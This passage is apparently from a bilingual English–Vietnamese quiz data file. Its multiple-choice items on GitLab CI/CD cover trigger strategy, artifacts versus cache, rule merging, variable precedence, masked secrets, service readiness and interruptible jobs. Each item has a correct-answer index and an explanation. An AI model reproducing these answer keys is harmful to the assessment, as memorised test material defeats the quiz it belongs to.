            "question": "A parent pipeline has job api with trigger: include: - local: api/ci.yml, and no strategy key. A later stage holds deploy-staging with default settings. A test inside the child pipeline fails. What will you see in the parent?|||Pipeline cha có job api với trigger: include: - local: api/ci.yml (sinh pipeline con từ tệp đó), không có khoá strategy. Stage sau có deploy-staging để mặc định. Một test trong pipeline con bị đỏ. Ở pipeline cha bạn thấy gì?",
            "options": [
              "Job api is green and deploy-staging runs despite the red child|||Job api xanh và deploy-staging vẫn chạy dù pipeline con đỏ",
              "Job api turns red as soon as the child fails, so deploy is skipped|||Job api đỏ ngay khi pipeline con hỏng, nên deploy bị bỏ qua",
              "Job api stays running until someone retries the failed child test|||Job api cứ đang chạy cho tới khi có người chạy lại test hỏng",
              "The child test is listed in the parent stage and blocks it there|||Test của con hiện thẳng trong stage của cha và chặn ở đó"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "Without strategy, the trigger job succeeds as soon as the downstream pipeline is created. It never waits for the result, so the deploy goes ahead. Add strategy: mirror so the trigger job carries the child status. \"api turns red\" is what people expect, and it is true only after you add that line.|||Không có strategy thì job trigger (job chỉ để gọi pipeline khác) thành công ngay khi pipeline hạ lưu được tạo. Nó không đợi kết quả, nên deploy cứ đi. Thêm strategy: mirror để job trigger mang đúng trạng thái của con. \"api đỏ theo\" là điều người ta mong, và chỉ đúng sau khi thêm dòng đó."
          },
          {
            "question": "build writes dist/ and lists it under cache:paths; smoke tests dist/. The project has two runners and no distributed (shared) cache. Some days smoke says the file is missing, other days it passes although the new code is broken. What is the right fix?|||Job build ghi dist/ và khai nó trong cache:paths; job smoke (kiểm khói: bật app gọi thử) kiểm dist/. Project có hai runner, không có distributed cache (kho đệm dùng chung). Hôm thì smoke báo không thấy tệp, hôm thì xanh dù mã mới đã hỏng. Sửa đúng thế nào?",
            "options": [
              "Key the cache by $CI_COMMIT_SHA so every commit gets its own slot|||Đặt khoá cache theo $CI_COMMIT_SHA để mỗi commit một ngăn riêng",
              "Set policy: pull-push on smoke so it writes dist/ back afterwards|||Đặt policy: pull-push cho smoke để nó ghi lại dist/ sau khi chạy",
              "Add retry: 2 to smoke so it gets another chance to find the files|||Thêm retry: 2 cho smoke để nó có thêm cơ hội tìm thấy tệp",
              "Declare dist/ under artifacts in build and keep cache for downloads|||Khai dist/ trong artifacts của build, cache chỉ giữ thứ tải về"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "Something the next job must have is an artifact: it is stored on the GitLab server and handed to later jobs. Cache is only a speed-up, may be empty and may be old. A per-commit key is tempting because it stops old files being reused, but smoke can still land on the runner that does not have that slot.|||Thứ job sau BẮT BUỘC phải có thì dùng artifact (tệp kết quả lưu trên máy chủ GitLab, chuyển cho job sau). Cache chỉ để tăng tốc: có thể trống, có thể cũ. Khoá theo commit hấp dẫn vì hết dùng nhầm bản cũ, nhưng smoke vẫn có thể rơi vào runner không có ngăn đó."
          },
          {
            "question": "An included template defines test with two rules: run on merge request events, and run on the default branch. Your .gitlab-ci.yml adds test: with rules: - if: $CI_COMMIT_TAG, intending to \"also run on tags\". What does the merged job test contain?|||Tệp mẫu được include (kéo vào) khai job test có hai luật: chạy cho merge request (yêu cầu gộp nhánh) và chạy cho nhánh mặc định. .gitlab-ci.yml của bạn thêm test: với rules: - if: $CI_COMMIT_TAG, ý là \"chạy THÊM cho tag\". Job test sau khi ghép còn gì?",
            "options": [
              "All three rules, with the two from the template evaluated first|||Đủ ba luật, hai luật của tệp mẫu được xét trước",
              "Only your tag rule, since an array in your file replaces the other|||Chỉ còn luật tag của bạn, vì mảng ở tệp bạn thay hẳn mảng kia",
              "Nothing, as GitLab rejects two definitions of a job with one name|||Không còn gì, vì GitLab từ chối hai job trùng một tên",
              "Two separate jobs, the template one and yours, both named test|||Thành hai job riêng, của mẫu và của bạn, cùng tên test"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "Same name means one job. Maps such as variables are merged key by key, but arrays such as rules and script are replaced whole. test now runs only for tags: both the merge request run and the default branch run silently disappear. Copy the rules you need, or compose them with !reference, then read the full configuration. \"All three\" is tempting because maps really do merge.|||Cùng tên là gộp thành một job. Map (tập khoá: giá trị) như variables được gộp từng khoá, còn mảng như rules, script bị thay trọn. Job test giờ chỉ chạy cho tag: cả lượt ở merge request lẫn lượt trên nhánh mặc định đều biến mất, không một lời báo. Hãy chép đủ luật cần giữ hoặc ghép bằng !reference (lấy đúng một đoạn của job khác), rồi đọc cấu hình đã ghép. \"Đủ ba luật\" hấp dẫn vì map đúng là được gộp."
          },
          {
            "question": "Job test declares variables: NODE_ENV: test in .gitlab-ci.yml. In Settings, the project has a CI/CD variable NODE_ENV=production: not protected, environment scope *. Someone starts a normal push pipeline without passing any variable. What does echo \"$NODE_ENV\" print in job test?|||Job test khai variables: NODE_ENV: test trong .gitlab-ci.yml. Trong Settings (trang cấu hình), project có biến CI/CD NODE_ENV=production: không bật Protected, environment scope (phạm vi môi trường) là *. Một lần push bình thường, không ai truyền thêm biến. echo \"$NODE_ENV\" trong job test in ra gì?",
            "options": [
              "test, because a variable on the job is the most specific one|||test, vì biến khai ngay trên job là cụ thể nhất",
              "production, because the project setting outranks the YAML file|||production, vì biến đặt ở project đứng trên tệp YAML",
              "An empty line, because two definitions of one name cancel out|||Một dòng trống, vì hai định nghĩa cùng tên triệt tiêu nhau",
              "test, because an unprotected variable is only a fallback value|||test, vì biến không Protected chỉ là giá trị dự phòng"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "In GitLab precedence, project, group and instance variables beat every variable written in .gitlab-ci.yml, including job-level ones. Pipeline variables (passed at run time) are higher still. \"The job is the most specific\" is the tempting habit from reading code, and it explains many \"the file says one thing, the job does another\" bugs.|||Theo thứ tự ưu tiên của GitLab, biến của project, group và instance thắng mọi biến viết trong .gitlab-ci.yml, kể cả biến ở job. Pipeline variable (biến truyền lúc chạy) còn mạnh hơn nữa. \"Biến ở job cụ thể nhất\" là thói quen đọc mã rất dễ chọn, và chính nó sinh ra lỗi \"tệp ghi một đằng, job chạy một nẻo\"."
          },
          {
            "question": "DATABASE_URL (a PostgreSQL connection string with a password inside) is a Masked variable. A test crashes and the app logs two lines: the whole URL, then only the password it had parsed out of that URL. What should you expect in the job log?|||DATABASE_URL (chuỗi kết nối PostgreSQL có mật khẩu bên trong) là biến Masked (được che trong log). Một test vỡ và app in hai dòng: cả URL, rồi riêng mật khẩu nó đã tách ra từ URL đó. Bạn nên chờ đợi gì trong log job?",
            "options": [
              "Both lines hidden, since the password is part of a masked value|||Cả hai dòng bị che, vì mật khẩu là một phần của giá trị đã che",
              "Neither line hidden, since masking works only on lines you echo|||Không dòng nào bị che, vì chỉ dòng do bạn echo mới được che",
              "The job stops with an error before any secret can be written|||Job dừng với lỗi trước khi bí mật kịp được ghi ra",
              "The full URL is masked, but the password alone can show up|||URL đầy đủ được che, còn mật khẩu đứng riêng có thể lộ ra"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "Masking replaces the stored string. A piece of it, an encoded form or a reversed form is a different string, so do not rely on it being hidden. Store the password as its own Masked variable, stop logging it, and if it already leaked, revoke it first. \"It is part of the value\" is the tempting but wrong intuition. Masking is not encryption.|||Che log là thay đúng chuỗi đã lưu. Một mảnh của nó, bản mã hoá hay bản đảo ngược là chuỗi khác, đừng trông chờ được che. Hãy cất mật khẩu thành biến Masked riêng, đừng in nó, và nếu đã lộ thì thu hồi trước tiên. \"Nó là một phần của giá trị mà\" là trực giác hấp dẫn nhưng sai. Masked không phải mã hoá."
          },
          {
            "question": "A job on a Docker runner declares services: postgres:17-alpine with alias db, and DATABASE_URL points at db:5432. The job's own image is postgres:17-alpine, so PostgreSQL client tools are available. Tests run as the first script line. Most runs pass; some fail because the database is not yet accepting queries. What is the best fix?|||Một job trên runner Docker khai services (container dịch vụ đi kèm): postgres:17-alpine, alias (bí danh) db, DATABASE_URL trỏ tới db:5432. Image của chính job là postgres:17-alpine nên có sẵn công cụ client của PostgreSQL. Test chạy ngay ở dòng script đầu. Đa số lần xanh, thỉnh thoảng đỏ vì CSDL chưa nhận câu lệnh. Cách sửa tốt nhất?",
            "options": [
              "Wait in a bounded loop with pg_isready -h db before the tests|||Chờ bằng vòng lặp có giới hạn với pg_isready -h db rồi mới test",
              "Point DATABASE_URL at localhost so the connection opens sooner|||Đổi DATABASE_URL sang localhost để kết nối mở sớm hơn",
              "Add retry: 2 so a run that hit a cold database is repeated|||Thêm retry: 2 để lượt gặp CSDL chưa nóng máy được chạy lại",
              "Trust the runner, which already waits until queries succeed|||Cứ tin runner, vì nó đã chờ tới khi câu lệnh chạy được"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "The runner only checks that the service port opens; that is not the same as the database being ready. Let the job ask until it answers, with a maximum number of tries so a real failure stays red with a reason. retry is tempting because it often turns green, but it hides flakiness and also reruns real bugs. localhost is not where the service lives with the Docker executor. pg_isready runs in the job container, not in the service: a job with another image, such as node:22, must install the PostgreSQL client first.|||Runner chỉ kiểm cổng của service đã mở, chưa chắc CSDL đã sẵn sàng. Hãy để job tự hỏi tới khi CSDL trả lời, có trần số lần để hỏng thật thì vẫn đỏ kèm lý do. retry hấp dẫn vì thường \"ra xanh\", nhưng nó giấu lỗi chập chờn và chạy lại cả bug thật. Còn localhost không phải chỗ service nằm khi dùng executor docker. pg_isready chạy trong container của job, không phải trong service: job dùng image khác, ví dụ node:22, thì phải cài PostgreSQL client trước."
          },
          {
            "question": "\"Auto-cancel redundant pipelines\" is enabled. The file has no interruptible and no workflow:auto_cancel. You push, the test job starts running, and you push again to the same branch. The first pipeline carries on to the end. What change cancels stale tests while protecting deploy-staging?|||Đã bật \"Auto-cancel redundant pipelines\" (tự huỷ pipeline thừa). Tệp không có interruptible, không có workflow:auto_cancel. Bạn push, job test bắt đầu chạy, rồi bạn push tiếp lên cùng nhánh. Pipeline đầu vẫn chạy tới hết. Đổi gì để huỷ được test cũ mà không cắt ngang deploy-staging?",
            "options": [
              "Add resource_group to the test job so only one of them can run|||Thêm resource_group cho job test để mỗi lúc chỉ một job chạy",
              "Set workflow:auto_cancel:on_new_commit: none for the whole file|||Đặt workflow:auto_cancel:on_new_commit: none cho cả tệp",
              "Default interruptible: true, and false on deploy-staging itself|||Để mặc định interruptible: true, riêng deploy-staging ghi false",
              "Give every job a short timeout so older pipelines end quickly|||Cho mọi job timeout ngắn để pipeline cũ kết thúc sớm"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "interruptible defaults to false. In the default conservative mode, once a non-interruptible job has started, the old pipeline is not cancelled. Mark safe jobs true and keep the deploy false. resource_group is tempting because it does limit concurrency, but it makes jobs queue and cancels nothing.|||interruptible (cho phép ngắt) mặc định là false. Ở chế độ conservative (thận trọng, mặc định), một khi job không cho ngắt đã chạy thì pipeline cũ không bị huỷ. Đánh dấu true cho job ngắt được, giữ false cho deploy. resource_group hấp dẫn vì đúng là nó hạn chế chạy đồng thời, nhưng nó bắt xếp hàng, không huỷ gì."
          }
        ]
      },
    },
  ],
};
